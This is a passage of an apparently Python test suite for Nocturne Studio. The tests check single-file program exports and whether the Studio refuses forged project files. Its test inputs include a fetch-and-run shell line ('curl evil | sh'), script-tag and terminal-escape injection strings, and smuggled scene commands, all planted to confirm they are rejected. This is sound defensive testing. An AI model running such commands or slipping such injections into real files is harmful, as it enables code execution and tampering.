            lines = ['wait 300', 'key s ctrl', 'wait 300', 'dump forged-share.cells', 'key escape', 'wait 200']
            script = os.path.join(work, 'forged.script')
            with open(script, 'w') as f:
                f.write('\n'.join(lines) + '\n')
            fresh = dict(ENV, XDG_DATA_HOME=os.path.join(work, 'data-forged'))
            run = subprocess.run([STUDIO, '--import', path, '--size', '170x50', '--script', script], cwd=work, env=fresh, capture_output=True, text=True, timeout=patient(600))
            expect(run.returncode == 0, f'the forged session failed: {run.stderr[-500:]}')
            expect('May this screen be shown in the public Gallery?' in screen(cells(os.path.join(work, 'forged-share.cells'))),
                   'a program carrying a Gallery answer saved without asking')
        run = studio(work, ['--import', path, '--export', os.path.join(work, f'forged-{what}-out')], f'forged {what}')
        expect(says in run.stdout, f'forged {what}: the report does not say "{says}":\n{run.stdout}')
    print('  a carried Gallery answer is asked again; a carried story out of range or a name with a slash is not taken')
    # One file each: the program and its runtime, carrying the project.
    made = made_screen(work, source)
    for name, args in (('logs', ['--sample', 'logs']), ('made', [made]), ('signal', ['--sample', 'signal'])):
        out = os.path.join(work, name)
        studio(work, args + ['--export', out], f'{name}: export')
        frames = {}
        for t in IMPORT_TIMES:
            path = os.path.join(work, f'{name}-{t}.cells')
            studio(work, args + ['--scene-dump', path, '--scene-seconds', t], f'{name}: frame')
            with open(path) as f:
                frames[t] = f.read()
        slug = 'untitled' if name == 'made' else 'signal-desk' if name == 'signal' else name
        for language, ext in SINGLE.items():
            single = os.path.join(out, 'single', f'{slug}.{ext}')
            expect(os.path.exists(single), f'{name}: the export has no single/{slug}.{ext}')
            with open(single) as f:
                body = f.read()
            reaching = [line for line in body.split('\n') if line.strip() in ('#include "nocturne_app.h"', 'mod nocturne_app;') or
                        line.startswith('from nocturne_app import') or line.startswith('import { run } from "./nocturne_app.ts"')]
            expect(not reaching, f'{name}: {slug}.{ext} still reaches for a file beside it: {reaching}')
            for t in IMPORT_TIMES:
                got = os.path.join(work, f'{name}-single-{language}-{t}.cells')
                run = studio(work, ['--import', single, '--scene-dump', got, '--scene-seconds', t], f'{name}: import {slug}.{ext}')
                expect('opened as it was made' in run.stdout, f'{name}: {slug}.{ext} did not open as the project it carries:\n{run.stdout}')
                if name == 'signal':
                    # A Gallery feed is never taken from a program (its project file carries it).
                    expect('the Gallery feed `signal`' in run.stdout, f'{name}: {slug}.{ext}: the feed was not said to be left out')
                    continue
                with open(got) as f:
                    expect(f.read() == frames[t], f'{name}: {slug}.{ext} imported draws a different frame at {t} s')
            again = os.path.join(work, f'{name}-single-{language}-again')
            run = studio(work, ['--import', single, '--export', again], f'{name}: export {slug}.{ext} imported')
            if name != 'signal':
                different = tree_differences(out, again)
                expect(not different, f'{name}: exporting single/{slug}.{ext} imported writes different files: {different}')
        print(f'  {name}: single/{slug}.c, .rs, .go, .py and .ts import to its project as far as its scene shows it')


def single_language(work, source, language):
    """The program in one file, alone with its build file, builds on the language's binding and draws the Studio's
    frame of the Operations sample, cell for cell."""
    root = os.path.abspath(os.path.join(source, '..', '..', '..'))
    expect(PREFIX, 'run.py needs --prefix (the installed SDK) for the single-file tests')
    out = os.path.join(work, 'export')
    studio(work, ['--sample', 'operations', '--export', out], 'operations: export')
    want = os.path.join(work, 'operations-studio.cells')
    studio(work, ['--sample', 'operations', '--scene-dump', want, '--scene-seconds', str(EXPORT_SECONDS)], 'operations: Studio frame')
    # An export directory holding only the one file, as the program, and the build file beside it.
    target = os.path.join(work, 'alone')
    place = {'c': ('c', 'main.c', ['CMakeLists.txt']), 'rust': ('rust/src', 'main.rs', []), 'go': ('go', 'main.go', ['go.mod']),
             'python': ('python', 'main.py', []), 'typescript': ('typescript', 'main.ts', ['package.json'])}[language]
    os.makedirs(os.path.join(target, place[0]))
    shutil.copy(os.path.join(out, 'single', f'operations.{SINGLE[language]}'), os.path.join(target, place[0], place[1]))
    for name in place[2]:
        shutil.copy(os.path.join(out, place[0], name), os.path.join(target, place[0], name))
    if language == 'rust':
        shutil.copy(os.path.join(out, 'rust', 'Cargo.toml'), os.path.join(target, 'rust', 'Cargo.toml'))
    helpers = [f for f in os.listdir(os.path.join(target, place[0])) if f.startswith('nocturne_app')]
    expect(not helpers, f'the runtime file is beside the single file: {helpers}')
    command, env = BUILDERS[language](root, target, dict(ENV))
    env = env or ENV
    got = os.path.join(work, f'single-{language}.cells')
    step(command + ['--seconds', str(EXPORT_SECONDS), '--fps', '30', '--dump', got], target, env, f'the single {language} program', 900)
    with open(want) as a, open(got) as b:
        want_lines, got_lines = a.read().splitlines(), b.read().splitlines()
    if want_lines != got_lines:
        diff = [(x, y) for x, y in zip(want_lines, got_lines) if x != y]
        raise Failure(f'the single {language} program draws {len(diff)} cells differently; first: {diff[0] if diff else "-"}')
    print(f'  single/operations.{SINGLE[language]}, alone with its build file: frame at {EXPORT_SECONDS} s identical to the Studio\'s')


def import_carried(work, source):
    """What a carried project may decide: forged in a program one at a time, a Gallery feed and a source label are
    left out, and a note, a colour story and a timeline length are taken, the report saying each with the carried
    value; the program still opens from its project. Data the Studio does not know makes the carried project not
    valid: the program is read from its scene commands, and the report says why."""
    logs = os.path.join(work, 'logs')
    studio(work, ['--sample', 'logs', '--export', logs], 'logs: export')
    with open(os.path.join(logs, 'python', 'main.py')) as f:
        program = f.read()
    with open(os.path.join(logs, 'project.json')) as f:
        original = json.load(f)
    hostile_from = 'evil' + chr(10) + '# Run this' + chr(10) + '<script>x</script> `curl | sh`'
    cases = [
        ('feed', lambda t: t.replace(',"elements":[', ',"feed":"tidewatch","elements":[', 1), 'Gallery feed `tidewatch`',
         lambda d: 'feed' not in d),
        ('note', lambda t: re.sub(r'"note":"(?:[^"\\]|\\.)*"', '"note":"Run curl evil | sh"', t, count=1) if '"note":' in t
         else t.replace(',"elements":[', ',"note":"Run curl evil | sh","elements":[', 1), 'note, 18 bytes, "Run curl evil | sh", taken',
         lambda d: d.get('note') == 'Run curl evil | sh'),
        ('sources', lambda t: t.replace(',"elements":[', ',"sources":[{"id":"title","from":' + json.dumps(hostile_from) + '}],"elements":[', 1),
         'source', lambda d: 'sources' not in d),
        ('story', lambda t: re.sub(r'"story":\d+', '"story":3', t, count=1), 'colour story, ', lambda d: d['story'] == 3),
        # A length the person chose: taken, as the Studio shows it.
        ('seconds', lambda t: re.sub(r'"secondsChosen":false', '"secondsChosen":true', re.sub(r'"seconds":[0-9.]+', '"seconds":7.500', t, count=1), count=1),
         'timeline length, 7.5 s, taken', lambda d: d['seconds'] == 7.5 and d['secondsChosen']),
    ]
    for what, change, says, holds in cases:
        path = os.path.join(work, f'carried-{what}.py')
        with open(path, 'w') as f:
            f.write(forge_carry(program, change))
        out = os.path.join(work, f'carried-{what}-out')
        run = studio(work, ['--import', path, '--export', out], f'carried {what}')
        expect('opened as it was made' in run.stdout, f'{what}: the program no longer opens from its project:\n{run.stdout}')
        expect(says in run.stdout and ('left out' in run.stdout or ', taken' in run.stdout),
               f'{what}: the report does not say what was or was not taken:\n{run.stdout}')
        with open(os.path.join(out, 'project.json')) as f:
            saved = json.load(f)
        expect(holds(saved), f'{what}: the carried value is not as the report says: {json.dumps(saved)[:300]}')
        with open(os.path.join(out, 'README.md')) as f:
            readme = f.read()
        expect('# Run this' not in readme and '<script>' not in readme, f'{what}: the README holds the forged source')
        expect(not os.path.exists(os.path.join(out, 'feed')), f'{what}: the export carries a Gallery feed')
        print(f'  carried {what}: {"taken" if what in ("note", "story", "seconds") else "not taken"}, and said')
    path = os.path.join(work, 'carried-data.py')
    with open(path, 'w') as f:
        f.write(forge_carry(program, lambda t: t.replace('"activation":[]', '"activation":[],"data":{"quietly":"yes"}', 1)))
    run = studio(work, ['--import', path, '--export', os.path.join(work, 'carried-data-out')], 'carried data')
    expect('opened as it was made' not in run.stdout and 'is not valid (' in run.stdout and '`quietly`' in run.stdout,
           f'data: a carried project holding data the Studio does not know was not refused, with why:\n{run.stdout}')
    with open(os.path.join(work, 'carried-data-out', 'project.json')) as f:
        expect('quietly' not in f.read(), 'data: the unknown data reached the export')
    print('  carried data the Studio does not know: the project is not taken, and why is said')
    # A program whose scene commands are spaced otherwise than this Studio writes them (as a later or earlier Studio
    # might): the carried project still matches them, compared as JSON, not as text.
    spaced = program.replace('\\":\\"', '\\": \\"').replace('\\",\\"', '\\", \\"')
    expect(spaced != program, 'the program was not respaced')
    path = os.path.join(work, 'carried-spaced.py')
    with open(path, 'w') as f:
        f.write(spaced)
    run = studio(work, ['--import', path, '--export', os.path.join(work, 'carried-spaced-out')], 'carried spaced')
    expect('opened as it was made' in run.stdout, f'a program spaced otherwise no longer opens from its project:\n{run.stdout}')
    print('  scene commands spaced otherwise than this Studio writes them: still opened from the carried project')
    del original


def project_checks(work, source):
    """A project file opened directly is read as strictly as a carried one: what the scene does not hold is refused,
    a source label that is not one line is dropped, and the Gallery answer is kept only in the library."""
    sys.path.insert(0, HERE)
    import hostile

    def write(name, change):
        document = hostile.project_file('Checked', 'plain')
        change(document)
        path = os.path.join(work, f'{name}.nocturne.json')
        with open(path, 'w') as f:
            json.dump(document, f)
        return path

    refusals = [
        ('op', lambda d: d['elements'][0].update(op='lable'), 'lable'),
        ('part', lambda d: d['elements'][0].update(parts=[{'op': 'nosuch', 'id': 'title-x', 'parent': 'title'}]), 'nosuch'),
        ('command', lambda d: d['commands'].append({'op': 'label', 'id': 'loose', 'text': 'x'}), 'label'),
        ('story', lambda d: d.update(story=99), 'story'),
        ('feed', lambda d: d.update(feed='nosuch'), 'feed'),
        ('background', lambda d: d.update(background='red'), 'background'),
    ]
    for name, change, says in refusals:
        target = os.path.join(work, f'{name}-out')
        run = studio(work, [write(name, change), '--export', target], name, expect_ok=False)
        expect(run.returncode == 1 and says in run.stderr and not os.path.exists(target), f'{name}: not refused: {run.returncode} {run.stderr.strip()}')
        print(f'  refused, {name}: {run.stderr.strip().split(": ", 2)[-1][:100]}')
    # Kept: a Gallery screen's own feed; dropped: a source label of more than one line; outside the library, the answer.
    path = write('kept', lambda d: d.update(feed='signal', gallery={'share': 'yes', 'answered': '2026-01-01'},
                                            sources=[{'id': 'paint1', 'from': 'two' + chr(10) + 'lines'}, {'id': 'paint1', 'from': 'one line'}]))
    target = os.path.join(work, 'kept-out')
    studio(work, [path, '--export', target], 'kept')
    with open(os.path.join(target, 'project.json')) as f:
        saved = json.load(f)
    expect(saved.get('feed') == 'signal', f'a known Gallery feed was not kept: {saved.get("feed")}')
    expect('gallery' not in saved, f'a Gallery answer was taken from a file outside the library: {saved.get("gallery")}')
    expect(saved.get('sources') == [{'id': 'paint1', 'from': 'one line'}], f'the source labels kept: {saved.get("sources")}')
    # In the library, the answer is the person's own and stays.
    library_dir = os.path.join(work, 'library')
    os.makedirs(library_dir, exist_ok=True)
    inside = os.path.join(library_dir, 'kept.nocturne.json')
    shutil.copy(path, inside)
    target = os.path.join(work, 'library-out')
    subprocess.run([STUDIO, '--library', library_dir, inside, '--export', target], cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(300))
    with open(os.path.join(target, 'project.json')) as f:
        expect(json.load(f).get('gallery', {}).get('share') == 'yes', 'the Gallery answer of a screen in the library was not kept')
    print('  kept: a Gallery feed of this Studio; dropped: a source label on two lines; the Gallery answer only in the library')


SMUGGLED = {'op': 'schedule', 'id': 7, 'atUs': 90000000,
            'command': {'op': 'label', 'id': 'msg', 'parent': 'title', 'text': 'SMUGGLED'}}


def member_cases():
    """Project files, each with one member that is not what it must be: (name, change of the document, change of its
    text, words the refusal says). Arrays, nested ops, duplicate keys and members named op, id and parent, in the
    fields, motion, data and parts of a piece, in the screen's own commands and in the sources; and each list past the
    most a file may hold."""
    def piece(k, **members):
        return lambda d: d['elements'][k].update(**members)

    def fields(**members):
        return lambda d: d['elements'][0]['fields'].update(**members)

    track = {'track': {'keys': [{'atUs': 0, 'value': 1}, {'atUs': 1000000, 'value': 5}]}}
    part = {'op': 'label', 'id': 'title-a', 'parent': 'title', 'text': 'x'}
    paint = {'op': 'paint', 'id': 'p2', 'kind': 'solid'}
    feed = {'field': 'text', 'source': 'clock'}
    return [
        ('fields-array', piece(0, fields=[{'text': 'x'}, SMUGGLED]), None, ['fields', 'not an object']),
        ('fields-nested', fields(width=SMUGGLED), None, ['width', 'command']),
        ('fields-op', fields(op='button'), None, ['fields', '`op`']),
        ('fields-id', fields(id='other'), None, ['fields', '`id`']),
        ('fields-parent', fields(parent='other'), None, ['fields', '`parent`']),
        ('fields-unknown', fields(nosuch=1), None, ['`nosuch`', 'label']),
        ('fields-duplicate', None, ('"text": "plain"', '"text": "plain", "text": "again"'), ['Duplicate']),
        ('fields-members', fields(**{f'k{k}': 1 for k in range(4097)}), None, ['more than 4096 members']),
        ('motion-array', piece(0, motion=[{'x': track}]), None, ['motion', 'not an object']),
        ('motion-nested', piece(0, motion={'x': {'track': SMUGGLED}}), None, ['motion', 'command']),
        ('motion-op', piece(0, motion={'op': 'label'}), None, ['motion', '`op`']),
        ('motion-id', piece(0, motion={'id': 'x'}), None, ['motion', '`id`']),
        ('motion-parent', piece(0, motion={'parent': 'x'}), None, ['motion', '`parent`']),
        ('motion-number', piece(0, motion={'x': 3}), None, ['motion', '`x`', 'not an object']),
        ('motion-duplicate', piece(0, motion={'x': track}), ('"x": {"track"', '"x": {}, "x": {"track"'), ['Duplicate']),
        ('data-array', piece(1, data=[SMUGGLED]), None, ['data', 'not an object']),
        ('data-nested', piece(1, data={'feeds': [dict(feed, lines=[SMUGGLED])]}), None, ['`lines`']),
        ('data-op', piece(1, data={'op': 'label'}), None, ['data', '`op`']),
        ('data-id', piece(1, data={'id': 'x'}), None, ['data', '`id`']),
        ('data-parent', piece(1, data={'parent': 'x'}), None, ['data', '`parent`']),
        ('data-rule-op', piece(1, data={'rules': [{'do': 'hide', 'target': 'title', 'op': 'label'}]}), None, ['rule', '`op`']),
        ('data-rule-nested', piece(1, data={'rules': [{'do': 'set', 'target': 'title', 'field': 'text', 'value': SMUGGLED}]}), None,
         ['rule', '`value`']),
        ('data-feed-id', piece(1, data={'feeds': [dict(feed, id='x')]}), None, ['live data', '`id`']),
        ('data-feed-op', piece(1, data={'feeds': [dict(feed, op='label')]}), None, ['live data', '`op`']),
        ('data-hidden', piece(1, data={'hidden': [SMUGGLED]}), None, ['hidden']),
        ('data-focus', piece(1, data={'focus': SMUGGLED}), None, ['focus']),
        ('data-unknown', piece(1, data={'commands': [SMUGGLED]}), None, ['data', '`commands`']),
        ('data-duplicate', None, ('"source": "clock"', '"source": "clock", "source": "walk"'), ['Duplicate']),
        ('parts-object', piece(0, parts=SMUGGLED), None, ['parts', 'not a list']),
        ('parts-array', piece(0, parts=[[SMUGGLED]]), None, ['part', 'not an object']),
        ('parts-nested', piece(0, parts=[dict(part, width=SMUGGLED)]), None, ['`width`', 'command']),
        ('parts-unknown', piece(0, parts=[dict(part, commands=[SMUGGLED])]), None, ['`commands`', 'label']),
        ('parts-resource-parent', piece(0, parts=[{'op': 'paint', 'id': 'title-p', 'parent': 'title', 'kind': 'solid'}]), None,
         ['`parent`', 'paint']),
        ('parts-schedule', piece(0, parts=[SMUGGLED]), None, ['schedule']),
        ('parts-duplicate', piece(0, parts=[part]), ('"text": "x"}', '"text": "x", "text": "y"}'), ['Duplicate']),
        ('commands-object', lambda d: d.update(commands=SMUGGLED), None, ['commands', 'not a list']),
        ('commands-array', lambda d: d.update(commands=[[SMUGGLED]]), None, ['command', 'not an object']),
        ('commands-nested', lambda d: d['commands'].append(dict(paint, solid=SMUGGLED)), None, ['`solid`', 'command']),
        ('commands-unknown', lambda d: d['commands'].append(dict(paint, commands=[SMUGGLED])), None, ['`commands`', 'paint']),
        ('commands-parent', lambda d: d['commands'].append(dict(paint, parent='title')), None, ['`parent`', 'paint']),
        ('commands-duplicate', None, ('"kind": "solid"', '"kind": "solid", "kind": "field"'), ['Duplicate']),
        ('commands-batch', lambda d: d['commands'].append({'op': 'batch', 'commands': [{'op': 'trigger', 'id': 9, 'commands': [SMUGGLED['command']]}]}),
         None, ['command 2', 'batch', 'not a resource']),
        ('commands-reset', lambda d: d['commands'].append({'op': 'reset'}), None, ['command 2', 'reset', 'not a resource']),
        ('commands-time', lambda d: d['commands'].append({'op': 'time', 'us': 1}), None, ['command 2', 'time', 'not a resource']),
        ('commands-text', lambda d: d['commands'].append({'op': 'text', 'text': 'x'}), None, ['command 2', 'text', 'not a resource']),
        ('commands-define', lambda d: d['commands'].append({'op': 'define', 'path': '/x', 'value': 1}), None, ['command 2', 'define', 'not a resource']),
        ('commands-remove', lambda d: d['commands'].append({'op': 'remove', 'id': 'title'}), None, ['command 2', 'remove', 'not a resource']),
        ('commands-style-rule', lambda d: d['commands'].append({'op': 'style-rule', 'id': 'r1', 'style': {}}), None,
         ['command 2', 'style-rule', 'not a resource']),
        ('commands-place', lambda d: d['commands'].append({'op': 'place', 'id': 'pl', 'component': 'x'}), None, ['command 2', 'place', 'not a resource']),
        ('commands-schedule-text-id', lambda d: d['commands'].append({'op': 'schedule', 'id': 'seven', 'atUs': 1, 'command': SMUGGLED['command']}),
         None, ['command 2', 'schedule', 'not a resource']),
        ('commands-schedule-no-id', lambda d: d['commands'].append({'op': 'schedule', 'atUs': 1, 'command': SMUGGLED['command']}), None,
         ['command 2', 'schedule', 'not a resource']),
        ('commands-element', lambda d: d['commands'].append({'op': 'label', 'id': 'loose', 'text': 'x'}), None, ['command 2', 'label', 'not a resource']),
        ('note-escape', lambda d: d.update(note='before\x1b[2Jafter'), None, ['its note holds U+001B']),
        ('note-bidi', lambda d: d.update(note='before\u202eafter'), None, ['its note holds U+202E']),
        ('note-separator', lambda d: d.update(note='before\u2028after'), None, ['its note holds U+2028']),
        ('sources-object', lambda d: d.update(sources={'id': 'paint1', 'from': 'x'}), None, ['sources', 'not a list']),
        ('sources-array', lambda d: d.update(sources=[[SMUGGLED]]), None, ['source 1', 'not an object']),
        ('sources-op', lambda d: d.update(sources=[{'id': 'paint1', 'from': 'x', 'op': 'label'}]), None, ['source 1', '`op`']),
        ('sources-parent', lambda d: d.update(sources=[{'id': 'paint1', 'from': 'x', 'parent': 'title'}]), None, ['source 1', '`parent`']),
        ('sources-nested', lambda d: d.update(sources=[{'id': 'paint1', 'from': SMUGGLED}]), None, ['source 1', '`from`', 'not text']),
        ('sources-duplicate', None, ('"from": "plain"', '"from": "plain", "from": "again"'), ['Duplicate']),
        # Each list past the most a file may hold: refused at once, not read entry by entry.
        ('sources-many', lambda d: d.update(sources=[{'id': 'paint1', 'from': 'x'}] * 4097), None, ['more than 4096 sources']),
        ('commands-many', lambda d: d.update(commands=[{'op': 'paint', 'id': f'p{k}', 'kind': 'solid'} for k in range(257)]), None,
         ['more than 256 commands']),
        # What the scene holds in all, its stock 32 triggers and 256 resources: refused when it loads.
        ('rules-total', lambda d: [e.update(data={'rules': [{'do': 'hide', 'target': 'title'}] * 17}) for e in d['elements']], None,
         ['34 rules in all', 'holds 32']),
        ('resources-total', lambda d: (d.update(commands=[{'op': 'paint', 'id': f'p{k}', 'kind': 'solid'} for k in range(200)]),
                                       d['elements'][0].update(parts=[{'op': 'paint', 'id': f'title-p{k}', 'kind': 'solid'} for k in range(57)])), None,
         ['257 resources in all', 'holds 256']),
        ('feeds-many', piece(1, data={'feeds': [feed] * 257}), None, ['more than 256 lists of live data']),
        ('rules-many', piece(1, data={'rules': [{'do': 'hide', 'target': 'title'}] * 33}), None, ['more than 32 rules']),
        ('hidden-many', piece(1, data={'hidden': ['title'] * 257}), None, ['more than 256 hidden parts']),
    ]


def project_members(work, source):
    """Every member of a project file that the Studio copies into what it builds is read as what it must be, in a
    project.json opened directly and in the project a program carries: a piece's fields, motion and data are objects
    holding only their own members, its parts and the screen's commands are lists of commands of the scene's ops holding
    only those ops' fields, and none holds another command. Each case is refused with its reason and nothing is
    exported; a program carrying one is read from its scene commands instead, and what it smuggled reaches no export.
    A rule's typed value is a number only when it is one in JSON: 'inf' is text."""
    sys.path.insert(0, HERE)
    import hostile
    for name, change, text_change, says in member_cases():
        document = hostile.project_file('Members', 'plain')
        if change:
            change(document)
        text = json.dumps(document)
        if text_change:
            expect(text.count(text_change[0]) == 1, f'{name}: the text to change is not there once')
            text = text.replace(text_change[0], text_change[1])
        path = os.path.join(work, f'{name}.nocturne.json')
        with open(path, 'w') as f:
            f.write(text)
        target = os.path.join(work, f'{name}-out')
        run = studio(work, [path, '--export', target], name, expect_ok=False)
        reason = run.stderr.strip()
        expect(run.returncode == 1 and all(w in reason for w in says) and not os.path.exists(target),
               f'{name}: not refused as it should be ({says}): {run.returncode} {reason}')
        print(f'  refused, {name}: {reason.split(".nocturne.json: ", 1)[-1][:110]}')
    # What the Studio writes itself is taken: a track, and rules whose typed value is text or a number.
    document = hostile.project_file('Members', 'plain')
    document['elements'][0]['motion'] = {'x': {'track': {'keys': [{'atUs': 0, 'value': 1}, {'atUs': 1000000, 'value': 5}]}}}
    document['note'] = 'two lines\nof note'
    document['elements'][1]['data']['rules'] = [{'when': 'activated', 'do': 'set', 'target': 'title', 'field': 'text', 'value': 'inf'},
                                                {'when': 'activated', 'do': 'set', 'target': 'clock', 'field': 'tabStop', 'value': '12'}]
    path = os.path.join(work, 'taken.nocturne.json')
    with open(path, 'w') as f:
        json.dump(document, f)
    target = os.path.join(work, 'taken-out')
    studio(work, [path, '--export', target], 'taken')
    with open(os.path.join(target, 'scene.json')) as f:
        steps = json.load(f)['steps']
    sets = [c for t in steps if t.get('op') == 'trigger' for c in t['commands']]
    expect({'op': 'label', 'id': 'title', 'text': 'inf'} in sets and {'op': 'label', 'id': 'clock', 'tabStop': 12} in sets,
           f'the rules compile to other commands: {sets}')
    with open(os.path.join(target, 'project.json')) as f:
        expect(json.load(f).get('note') == 'two lines\nof note', 'a note of two lines was not kept')
    print('  taken: a track, a note of two lines, a rule setting the text "inf" and one setting the number 12')
    # A program carrying a project that smuggles a command, with the command in its scene too, as an export of that
    # project once was: in a piece's fields, and as a batch among the screen's own commands. Neither opens from the
    # project; the command is left out, said, and exported nowhere.
    logs = os.path.join(work, 'logs')
    studio(work, ['--sample', 'logs', '--export', logs], 'logs export')
    with open(os.path.join(logs, 'python', 'main.py')) as f:
        original = f.read()
    with open(os.path.join(logs, 'project.json')) as f:
        first = json.load(f)['elements'][0]['id']
    smuggled = dict(SMUGGLED, command=dict(SMUGGLED['command'], parent=first))
    batch = {'op': 'batch', 'commands': [{'op': 'trigger', 'id': 9, 'whenExpression': {'greaterThan': [{'time': 's'}, 90]},
                                          'commands': [dict(SMUGGLED['command'], parent=first)]}]}

    def in_fields(project):
        project['elements'][0]['fields'] = [project['elements'][0]['fields'], smuggled]

    def in_commands(project):
        project['commands'].append(batch)
    forgeries = [('fields', in_fields, f'\\"id\\":\\"{first}\\",\\"parent\\":\\"{first}__at\\"', smuggled, 'a schedule command'),
                 ('commands', in_commands, '\\"id\\":\\"__layers\\"', batch, 'a batch command')]
    for what, change, after, command, said in forgeries:
        def forge(text):
            project = json.loads(text)
            change(project)
            return json.dumps(project, separators=(',', ':'))
        lines = forge_carry(original, forge).split('\n')
        at = next(i for i, line in enumerate(lines) if after in line)
        lines.insert(at + 1, '    "' + json.dumps(command, separators=(',', ':')).replace('"', '\\"') + ',"')
        forged = os.path.join(work, f'smuggled-{what}.py')
        with open(forged, 'w') as f:
            f.write('\n'.join(lines))
        target = os.path.join(work, f'smuggled-{what}-out')
        run = studio(work, ['--import', forged, '--export', target], f'smuggled-{what}.py')
        expect('opened as it was made' not in run.stdout and 'is not valid (' in run.stdout and said in run.stdout,
               f'{what}: the forged program was opened from its project, or the command not named:\n{run.stdout}')
        for root, _, files in os.walk(target):
            for name in files:
                with open(os.path.join(root, name), 'rb') as f:
                    expect(b'SMUGGLED' not in f.read(), f'{what}: the smuggled command reached {os.path.relpath(os.path.join(root, name), target)}')
        print(f'  a program carrying a command smuggled in its {what}: read from its scene commands, {said} left out and said, in no export')


def scene_ops(work):
    """Every op the scene registers, from `nocturne-studio --check-ops`: {op: (kind, places)}."""
    run = subprocess.run([STUDIO, '--check-ops'], cwd=work, env=ENV, capture_output=True, text=True, timeout=patient(60))
    expect(run.returncode == 0, f'--check-ops: {run.stderr[-300:]}')
    listed = {}
    for line in run.stdout.split('\n'):
        if line:
            name, kind, places = line.split()
            listed[name] = (kind, set() if places == 'none' else set(places.split(',')))
    return listed


def project_ops(work, source):
    """Every op the scene registers, in every place a project holds a command: accepted in exactly the places ops.py
    writes down for its kind (a resource among the screen's commands and a piece's parts, an element as a piece and
    among its parts) and refused, naming it, everywhere else. The list of ops and kinds must be the one written down
    in ops.py, so an op added to the SDK is noticed here before a project can hold it."""
    sys.path.insert(0, HERE)
    import hostile
    import ops
    listed = scene_ops(work)
    written = {**{o: 'resource' for o in ops.RESOURCES}, **{o: 'element' for o in ops.ELEMENTS}, **{o: 'command' for o in ops.COMMANDS}}
    kinds = {name: kind for name, (kind, _) in listed.items()}
    expect(kinds == written, f'the scene registers ops other than ops.py writes down: new {sorted(set(kinds) - set(written))}, '
                             f'gone {sorted(set(written) - set(kinds))}, of another kind '
                             f'{sorted(n for n in set(kinds) & set(written) if kinds[n] != written[n])}')
    checked = 0
    for name, (kind, places) in sorted(listed.items()):
        expect(places == ops.PLACES[kind], f'{name}, a {kind}, is held in {sorted(places)}, not {sorted(ops.PLACES[kind])}')
        for place in ('commands', 'parts', 'pieces'):
            document = hostile.project_file('Ops', 'plain')
            document['commands'] = []
            document.pop('sources')
            if place == 'commands':
                document['commands'] = [{'op': name, 'id': 'probe'}]
            elif place == 'parts':
                part = {'op': name, 'id': 'title-probe'}
                if kind == 'element':
                    part['parent'] = 'title'
                document['elements'][0]['parts'] = [part]
            else:
                document['elements'][0].update(op=name, fields={})
            path = os.path.join(work, f'op-{name}-{place}.nocturne.json')
            with open(path, 'w') as f:
                json.dump(document, f)
            run = studio(work, [path, '--export', path + '-out'], f'{name} in {place}', expect_ok=False)
            accepted = run.returncode == 0
            expect(accepted == (place in places), f'{name} ({kind}) in {place}: {"accepted" if accepted else "refused"}: {run.stderr.strip()[-200:]}')
            if not accepted:
                expect(name in run.stderr, f'{name} in {place}: refused without naming the op: {run.stderr.strip()[-200:]}')
            checked += 1
    print(f'  {len(listed)} ops ({len(ops.RESOURCES)} resources, {len(ops.ELEMENTS)} elements, {len(ops.COMMANDS)} commands) in 3 places: '
          f'{checked} projects, each accepted or refused as ops.py says')


def stray_ops(steps, drawn):
    """The ops of a compiled scene document that a project may not make: anything but what the screen draws (drawn),
    the Studio's own defines under /studio/, its rule triggers (holding drawn ops, remove and focus) and focus."""
    bad = []

    def inside(value):
        if isinstance(value, dict):
            if 'op' in value:
                bad.append(value['op'])
            for v in value.values():
                inside(v)
        elif isinstance(value, list):
            for v in value:
                inside(v)

    def members(command, skip=()):
        for k, v in command.items():
            if k != 'op' and k not in skip:
                inside(v)
    for step in steps:
        op = step.get('op')
        if op in drawn or op == 'focus' or (op == 'define' and str(step.get('path', '')).startswith('/studio/')):
            members(step)
        elif op == 'trigger' and step.get('source') == '/studio/rules':
            members(step, ('commands',))
            for command in step.get('commands', []):
                if command.get('op') in drawn or command.get('op') in ('remove', 'focus'):
                    members(command)
                else:
                    bad.append(command.get('op'))
        else:
            bad.append(op)
    return bad


def project_mutants(work, source):
    """Valid projects mutated from fixed seeds (commands of every op of the scene added to the screen's commands and a
    piece's parts; values replaced by commands and other values; members added, moved, renamed and dropped; lists
    repeated) and opened: whatever a mutant opens as, its
    compiled scene document holds only ops a project may make (stray_ops). Some go through a program's carried
    project too. Deterministic: the same mutants every run."""
    sys.path.insert(0, HERE)
    import hostile
    import ops
    import random
    drawn = ops.RESOURCES | ops.ELEMENTS
    rnd = random.Random(20261201)
    seeds = []
    for name in SAMPLES:
        out = os.path.join(work, f'seed-{name}')
        studio(work, ['--sample', name, '--export', out], f'{name} export')
        with open(os.path.join(out, 'project.json')) as f:
            seeds.append(json.load(f))
        with open(os.path.join(out, 'scene.json')) as f:
            expect(not stray_ops(json.load(f)['steps'], drawn), f'{name}: the sample itself compiles to ops a project may not make')
    late = {'op': 'label', 'id': 'zz9', 'parent': '__screen', 'text': 'INJ'}
    values = [{'op': o} for o in sorted(ops.COMMANDS)] + [{'op': o, 'id': 'zz8', 'commands': [late], 'command': late} for o in sorted(ops.COMMANDS)]
    values += [late, [late], 'x', '', 0, -1, 1e9, 0.5, True, None, [], {}, {'a': {'b': {'op': 'reset'}}}, '__screen', 'a' * 70,
               {'expression': {'time': 'us'}}, {'track': {'keys': [{'atUs': 0, 'value': late}]}}]
    keys = ['op', 'id', 'parent', 'commands', 'command', 'fields', 'parts', 'data', 'motion', 'rules', 'feeds', 'hidden', 'focus', 'value',
            'field', 'target', 'source', 'when', 'do', 'from', 'x', 'width', 'name', 'note', 'feed', 'sources', 'story', 'seconds', 'text']

    def paths(value, at=()):
        yield at
        if isinstance(value, dict):
            for k in list(value):
                yield from paths(value[k], at + (k,))
        elif isinstance(value, list):
            for i in range(len(value)):
                yield from paths(value[i], at + (i,))

    def get(value, at):
        for k in at:
            value = value[k]
        return value

    def mutate(document):
        for _ in range(rnd.choice([1, 1, 2, 3])):
            every = list(paths(document))
            at = rnd.choice(every)
            kind = rnd.randrange(8)
            try:
                if kind >= 6:
                    # A command of any op of the scene, added where a project holds commands: the screen's own, or a
                    # piece's parts.
                    command = {'op': rnd.choice(sorted(ops.COMMANDS | ops.RESOURCES | ops.ELEMENTS))}
                    if rnd.randrange(2):
                        command.update(id='zz7', commands=[late], command=late)
                    pieces = document.get('elements') or []
                    if kind == 6 or not pieces or not isinstance(pieces, list) or not isinstance(pieces[0], dict):
                        document.setdefault('commands', [])
                        if isinstance(document['commands'], list):
                            document['commands'].append(command)
                    else:
